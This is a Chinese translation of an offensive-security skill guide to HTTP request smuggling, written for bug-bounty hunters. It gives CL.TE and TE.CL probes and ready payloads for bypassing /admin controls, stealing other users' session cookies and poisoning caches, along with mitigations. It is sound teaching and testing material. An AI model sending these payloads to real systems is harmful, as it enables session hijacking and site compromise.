---
name: http-request-smuggling-desync
title: HTTP 请求走私（失步攻击）
description: 识别并利用由前端代理（负载均衡器、CDN）与后端服务器对 Content-Length 和 Transfer-Encoding 头部解析不一致所导致的 HTTP 请求走私（HTTP 失步）漏洞。利用该漏洞可绕过安全控制、劫持用户会话并投毒 Web 缓存。
platforms: [all]
severity_hint: 按实际影响评估（原难度：expert）
tags: [http-request-smuggling, desync, cl-te, te-cl, cache-poisoning, request-smuggling]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/http-request-smuggling-desync/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# HTTP 请求走私（失步攻击）

## 使用场景
- 当目标应用架构涉及前端负载均衡器、反向代理或 CDN（例如 Cloudflare、HAProxy、AWS ALB）映射到多样化的后端服务器时。
- 当你需要绕过前端 WAF 或访问受限的内部管理面板时。
- 针对其他用户实施高影响攻击，例如捕获其携带会话 Cookie 的 HTTP 请求，或用恶意响应投毒前端缓存。

## 前置条件
- 漏洞赏金项目提供的授权范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：识别基础设施缺陷

```text
# 概念：HTTP/1.1 允许通过 Content-Length（CL）或
# Transfer-Encoding: chunked（TE）来指定请求边界。如果你同时发送这两个头部，
# 而前端与后端服务器优先采用不同的头部，它们就会对请求在哪里结束产生分歧。

# 要求：你必须小心地操纵行结束符（`\r\n`）。不要让工具
# 自动更新你的 Content-Length 头部！

# 1. 探测 CL.TE（前端使用 CL，后端使用 TE）
# 如果存在 CL.TE 漏洞，该请求会触发超时或严重延迟。

POST / HTTP/1.1
Host: target.com
Content-Length: 4
Transfer-Encoding: chunked

1
Z
Q

# 解释：前端读取 4 个字节（"1\r\nZ"）。后端按分块编码读取，
# 看到分块大小为 1（'Z'），随后期待下一个分块大小却收到 'Q'。它会一直挂起等待终止符。

# 2. 探测 TE.CL（前端使用 TE，后端使用 CL）
POST / HTTP/1.1
Host: target.com
Content-Length: 6
Transfer-Encoding: chunked

0

X

# 解释：前端按分块读取，看到 0（分块结束），转发请求。
# 后端读取 Content-Length 6。它会越过 "0\r\n\r\n" 继续读取，并等待 'X' 补满这 6 个字节。
```

### 阶段 2：漏洞利用 —— CL.TE 绕过前端控制

```text
# 目标：访问前端代理通常会拦截的 `/admin` 面板。

# Payload：
POST / HTTP/1.1
Host: target.com
Content-Length: 43
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: localhost


# 发生了什么：
# 1. 前端使用 Content-Length（43 字节）。它把整个数据块视为一个请求并转发。
# 2. 后端使用 Transfer-Encoding。它读到 "0" 就认为第一个请求已经结束。
# 3. 后端看到剩余的字节（`GET /admin...`），并认为这是下一个传入 HTTP 请求的开头。
# 4. 你成功地把一个指向 `/admin` 的请求藏在一个正常的 POST 请求内部走私了出去。
```

### 阶段 3：漏洞利用 —— 捕获其他用户的请求

```text
# 目标：迫使后端把下一个无辜用户的请求追加到你的走私请求之后。

# Payload（向一个会把数据回显给我们的评论表单走私请求）：
POST / HTTP/1.1
Host: target.com
Content-Length: 176
Transfer-Encoding: chunked

0

POST /post_comment HTTP/1.1
Host: target.com
Content-Length: 800
Content-Type: application/x-www-form-urlencoded

comment=Please capture this:

# 发生了什么：
# 1. 我们走私了这个 POST 评论请求。
# 2. 注意我们的走私请求声明 Content-Length: 800，但我们没有提供更多字节。
# 3. 后端开始等待。
# 4. 一位无辜的受害者访问站点：`GET / HTTP/1.1\r\nCookie: session=xyz...`
# 5. 后端收到了受害者的请求，却认为那是我们评论 Payload 中缺失的 800 字节！
# 6. 我们查看自己的评论页面，就能看到受害者原始的 HTTP 请求，包括其会话 Cookie。
```

### 阶段 4：漏洞利用 —— 通过走私实施缓存投毒

```text
# 目标：指示前端缓存把一段恶意响应映射到一个无害的 URL 上。

# Payload：
POST / HTTP/1.1
Host: target.com
Content-Length: 130
Transfer-Encoding: chunked

0

GET /malicious-xss-endpoint HTTP/1.1
Host: target.com


# 发生了什么：
# 1. 攻击者发送走私 Payload。
# 2. 紧接着，攻击者请求 `GET /innocent-script.js`。
# 3. 后端回应那个走私请求（`/malicious-xss-endpoint`），并沿套接字发送回去。
# 4. 前端收到了恶意响应，却以为它是 `GET /innocent-script.js` 的响应！
# 5. 前端把该恶意文件缓存为 `innocent-script.js`。整个站点失陷。
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Use Burp HTTP Request Smuggler Extension] --> B{Vulnerability Found?}
    B -->|Yes - CL.TE| C[Construct CL.TE payloads]
    B -->|Yes - TE.CL| D[Construct TE.CL payloads]
    B -->|No| E[Ensure HTTP/2 is disabled. Smuggling is primarily an HTTP/1.1 flaw.]
    C --> F{Objective?}
    D --> F
    F --> G[Bypass WAF/Admin restrictions]
    F --> H[Capture User Sessions]
    F --> I[Web Cache Poisoning]
```


## 🔵 蓝队检测与防御
- **HTTP/2**：端到端采用 HTTP/2。HTTP/2 对请求（流）使用严格的二进制分帧，而非解析基于字符串的行结束符，从根本上消除了请求走私所必需的歧义。
- **头部规范化**：配置前端代理无条件剥离或规范化相互冲突的头部。如果某个请求同时包含 `Content-Length` 与 `Transfer-Encoding`，代理必须直接以 HTTP 400 Bad Request 拒绝它。
- **连接复用**：虽然对性能并不理想，但禁用后端 HTTP 连接复用（Keep-Alive）会迫使代理为每个已解析的请求打开新的 TCP 套接字，从而阻止走私字节渗入后续用户请求。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| CL.TE | 前端使用 Content-Length，后端依赖 Transfer-Encoding |
| TE.CL | 前端使用 Transfer-Encoding，后端依赖 Content-Length |
| 请求走私 | 利用解析差异，把一个次级 HTTP 请求隐藏在主体 HTTP 请求的正文内部 |

## 输出格式
```
漏洞赏金报告：通过 HTTP 请求走私绕过管理限制
==========================================================
漏洞：HTTP 请求走私（CL.TE）
严重程度：严重（CVSS 9.8）
目标：前端 CDN -> 后端应用集群

描述：
应用的前端 CDN 优先采用 `Content-Length` 头部，而后端应用服务器优先采用 `Transfer-Encoding: chunked` 头部。这一差异使攻击者能够在正常的 POST 正文中走私隐藏的 HTTP 请求。

通过向受限的 `/admin/delete_user` 端点走私请求，攻击者可以执行管理操作，完全绕过 CDN 的 Web 应用防火墙（WAF）与基于路径的访问控制。

复现步骤：
1. 在 Burp Repeater 中，关闭顶部菜单里的 "Update Content-Length"。
2. 发送以下 CL.TE Payload：
   POST / HTTP/1.1
   Host: target.com
   Content-Length: [size]
   Transfer-Encoding: chunked

   0\r\n
   \r\n
   POST /admin/delete_user?id=5 HTTP/1.1\r\n
   Host: localhost\r\n
   \r\n
3. 观察到后端执行了该管理操作。

影响：
严重。完全绕过所有前端路由与安全控制。通过捕获后续用户被映射到攻击者走私请求体的会话 Cookie，可能导致大规模账户接管。
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- PortSwigger：[HTTP 请求走私](https://portswigger.net/web-security/request-smuggling)
- PortSwigger：[进阶请求走私（HTTP/2）](https://portswigger.net/research/http2)
- RFC 7230：第 3.3.3 节（消息正文长度）

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/http-request-smuggling-desync/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
